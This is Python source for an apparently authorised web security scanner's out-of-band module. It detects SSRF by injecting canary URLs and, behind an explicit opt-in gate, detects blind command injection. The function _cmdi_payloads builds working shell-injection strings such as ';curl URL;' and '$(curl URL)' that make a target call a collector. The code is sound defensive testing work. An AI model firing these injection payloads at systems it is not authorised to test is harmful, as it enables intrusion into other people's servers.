"""Out-of-band (OOB / OAST) detection core — B2.5a, SSRF tier (§1-compliant).

A callback is unambiguous proof: inject a unique canary URL, and if the target
reaches out to it, only the vulnerability could have caused that. This module is the
collector-agnostic core — a `Canary` model, an `OOBClient` protocol (satisfied by a
real Interactsh client or the in-memory mock here), a pure `correlate`, and the SSRF
runner.

SSRF tier is INSIDE the §1 contract: the injected payload is a **benign URL**
(`http://<canary>/`) — we ask the app to fetch a harmless address; if it does, that's
SSRF. No command, no query, no evasion — the same spirit as the inert XSS marker. The
exploit-payload OOB classes (blind cmdi / SQLi-DNS / XXE) are NOT here; they are gated
behind an explicit opt-in (see `claude/drag0n-b2-5-oob-design.md`, Tier B) and not built
until the user opts in.

Abstain, never clean: a param with no callback is NOT proven safe (SSRF may need a
scheme/host the canary didn't match) — it is recorded as tested, never as "no vuln".
"""
from __future__ import annotations

import http.server
import secrets as _secrets
import socketserver
import threading
import time
from dataclasses import dataclass
from typing import Callable

from ..findings import Finding
from ..scope import ScopeError
from .active import ActiveResult, is_auth_wall
from .http import with_query


@dataclass
class Canary:
    id: str
    host: str
    url: str


class MockOOBClient:
    """In-memory OOB client for tests. `fire(host|id)` simulates the target contacting
    the canary (a back-end request); `poll()` returns the ids that have fired."""
    def __init__(self, domain: str = "oob.test.invalid"):
        self._domain = domain
        self._by_host: dict = {}
        self._fired: set = set()

    def new_canary(self) -> Canary:
        cid = _secrets.token_hex(6)
        host = f"{cid}.{self._domain}"
        self._by_host[host] = cid
        return Canary(id=cid, host=host, url=f"http://{host}/")

    def fire(self, host_or_id: str) -> None:
        self._fired.add(self._by_host.get(host_or_id, host_or_id))

    def poll(self) -> set:
        return set(self._fired)

    def close(self) -> None:
        pass


class BuiltinHTTPCollector:
    """Self-contained HTTP OOB collector — zero external infra, works fully OFFLINE.

    drag0n spins up a small HTTP server; a canary is ``http://<advertise>/<id>``. When
    the target fetches it (SSRF, or an HTTP command-injection payload), the request lands
    here and we record the id in the path. No DNS, no internet, no interactsh — only that
    the target can reach the collector's address (the same host for a localhost target, or
    a LAN/bridge IP the target can route to for a container). Built for YCTP's air-gapped
    constraint. (interactsh remains an optional adapter for DNS-only classes.)

    advertise_base is the URL the TARGET should hit (e.g. http://172.17.0.1:8899 for a
    container reaching the host); it may differ from the bind address. Defaults to
    http://127.0.0.1:<port> for a same-host target — zero configuration.
    """
    def __init__(self, advertise_base: str = "", bind_host: str = "127.0.0.1", port: int = 0):
        self._fired: set = set()
        self._lock = threading.Lock()
        fired, lock = self._fired, self._lock

        class _H(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):  # silence
                pass

            def _hit(self):
                cid = self.path.strip("/").split("/")[0].split("?")[0]
                if cid:
                    with lock:
                        fired.add(cid)
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")
            do_GET = _hit
            do_POST = _hit

        self._srv = socketserver.ThreadingTCPServer((bind_host, port), _H)
        self._srv.daemon_threads = True
        self._port = self._srv.server_address[1]
        self._advertise = (advertise_base.rstrip("/") if advertise_base
                           else f"http://{bind_host or '127.0.0.1'}:{self._port}")
        threading.Thread(target=self._srv.serve_forever, daemon=True).start()

    @property
    def port(self) -> int:
        return self._port

    @property
    def advertise(self) -> str:
        return self._advertise

    def new_canary(self) -> Canary:
        cid = _secrets.token_hex(8)
        host = self._advertise.split("://", 1)[-1]
        return Canary(id=cid, host=host, url=f"{self._advertise}/{cid}")

    def poll(self) -> set:
        with self._lock:
            return set(self._fired)

    def close(self) -> None:
        try:
            self._srv.shutdown()
            self._srv.server_close()
        except Exception:
            pass


_OOB_META = {
    "ssrf": ("CWE-918", "Server-Side Request Forgery (confirmed)",
             "Validate/allowlist outbound request targets; block internal addresses; "
             "do not fetch user-supplied URLs where not required."),
    "cmdi": ("CWE-78", "Blind OS command injection (confirmed)",
             "Never pass user input to a shell; use parameterized exec APIs with an "
             "argument vector (no shell), and an allowlist of permitted operations."),
}


def _cmdi_payloads(canary_url: str) -> list:
    """Benign command-injection canaries for several shell contexts. Each merely fetches
    our canary URL (whose path carries the unique id, so a callback is attributable) —
    NEVER a destructive command. Gated behind allow_oob_exploit (see run_cmdi_oob)."""
    u = canary_url
    return [f";curl {u};", f"|curl {u}", f"$(curl {u})", f"`curl {u}`", f"&curl {u}&"]


def _mk_oob_finding(url: str, param: str, kind: str, canary_id: str) -> Finding:
    cwe, title, remediation = _OOB_META.get(
        kind, ("CWE-918", f"Out-of-band interaction ({kind})", "Validate outbound requests."))
    return Finding(
        title=f"{title} in '{param}'",
        target=url, source_tool="dast",
        evidence={"type": f"dast-oob-{kind}", "param": param, "location": "query",
                  "verdict": "validated", "canary": canary_id,
                  "poc": (f"a unique canary injected at '{param}' received an out-of-band "
                          f"callback — the target contacted our collector"),
                  "evidence_ids": ["oob-" + canary_id]},
        cwe=cwe, severity="high", confidence=0.95, status="validated",
        description=(f"Parameter '{param}': an out-of-band canary injected here triggered a "
                     f"callback to our collector — proof the server made a request it should "
                     f"not. Benign URL canary only; nothing fetched or changed on our side."),
        remediation=remediation,
    )


def correlate(mapping: dict, fired: set) -> list:
    """Pure: map fired canary ids back to their injection point → validated findings.

    mapping: canary_id -> (url, param, kind). A fired id with no mapping is ignored
    (not ours / stale). One finding per fired, mapped canary.
    """
    out = []
    for cid in fired:
        if cid in mapping:
            url, param, kind = mapping[cid]
            out.append(_mk_oob_finding(url, param, kind, cid))
    return out


def run_ssrf_oob(points, scope, send: Callable, oob, *,
                 max_requests: int = 200, settle: float = 2.0,
                 allow_state_changing: bool = False) -> ActiveResult:
    """SSRF via OOB (Tier A, in-contract). Inject a benign canary URL per query point,
    let the target settle, then poll the collector. A callback = validated SSRF."""
    res = ActiveResult()
    mapping: dict = {}
    for p in points:
        if not getattr(p, "param", ""):
            continue
        if p.location != "query":
            if p.location in ("body", "cookie", "header") and not allow_state_changing:
                res.skipped_state_changing += 1
            continue
        if res.requests_made >= max_requests:
            res.capped = True
            break
        try:
            c = oob.new_canary()
            r = send("GET", with_query(p.url, p.param, c.url))
            res.requests_made += 1
            if not r.ok:
                res.inconclusive += 1
                continue
            if is_auth_wall(r):
                res.auth_required += 1
                continue
            res.tested += 1
            mapping[c.id] = (p.url, p.param, "ssrf")
        except ScopeError:
            res.inconclusive += 1
            continue

    if mapping:
        if settle > 0:
            time.sleep(settle)   # give the target time to make the back-end request
        res.findings.extend(correlate(mapping, oob.poll()))

    _append_oob_coverage(res, "oob-ssrf")
    return res


def _append_oob_coverage(res: ActiveResult, stage: str) -> None:
    callbacks = len([f for f in res.findings if f.status == "validated"])
    res.findings.append(Finding(
        title=f"DAST {stage} coverage",
        target="(oob checks)", source_tool="dast",
        evidence={"type": "coverage", "stage": stage, "tested": res.tested,
                  "inconclusive": res.inconclusive, "auth_required": res.auth_required,
                  "requests": res.requests_made, "capped": res.capped, "callbacks": callbacks},
        severity="informational", confidence=0.9, status="candidate",
        description=(f"{stage} checks: tested {res.tested} query param(s); {callbacks} "
                     f"callback(s); {res.auth_required} behind an auth wall; "
                     f"{res.inconclusive} inconclusive. A param with no callback is NOT "
                     f"proven safe."),
    ))


def run_cmdi_oob(points, scope, send: Callable, oob, *, allow_oob_exploit: bool = False,
                 max_requests: int = 200, settle: float = 2.0,
                 allow_state_changing: bool = False) -> ActiveResult:
    """Blind OS command injection via OOB — EXPLOIT TIER, GATED.

    This injects working (if benign) command-injection payloads, so it is OFF unless
    the caller passes allow_oob_exploit=True (wired to --confirm-oob-exploit AND a scope
    allow_oob_exploit:true). Disabled → nothing is sent; an honest coverage note says so.
    Enabled → one canary per point, benign lookup payloads across shell contexts; a
    callback = validated command injection.
    """
    res = ActiveResult()
    if not allow_oob_exploit:
        res.findings.append(Finding(
            title="DAST oob-cmdi coverage",
            target="(oob checks)", source_tool="dast",
            evidence={"type": "coverage", "stage": "oob-cmdi", "tested": 0,
                      "enabled": False},
            severity="informational", confidence=0.9, status="candidate",
            description=("OOB command-injection (exploit tier) is DISABLED — it requires "
                         "--confirm-oob-exploit AND scope allow_oob_exploit:true. No "
                         "command-injection payloads were sent."),
        ))
        return res

    mapping: dict = {}
    for p in points:
        if not getattr(p, "param", ""):
            continue
        if p.location != "query":
            if p.location in ("body", "cookie", "header") and not allow_state_changing:
                res.skipped_state_changing += 1
            continue
        if res.requests_made >= max_requests:
            res.capped = True
            break
        c = oob.new_canary()
        sent_ok = False
        for payload in _cmdi_payloads(c.url):
            if res.requests_made >= max_requests:
                res.capped = True
                break
            try:
                r = send("GET", with_query(p.url, p.param, payload))
                res.requests_made += 1
                if not r.ok:
                    res.inconclusive += 1
                    continue
                if is_auth_wall(r):
                    res.auth_required += 1
                    continue
                sent_ok = True
            except ScopeError:
                res.inconclusive += 1
                continue
        if sent_ok:
            res.tested += 1
            mapping[c.id] = (p.url, p.param, "cmdi")

    if mapping:
        if settle > 0:
            time.sleep(settle)
        res.findings.extend(correlate(mapping, oob.poll()))
    _append_oob_coverage(res, "oob-cmdi")
    return res
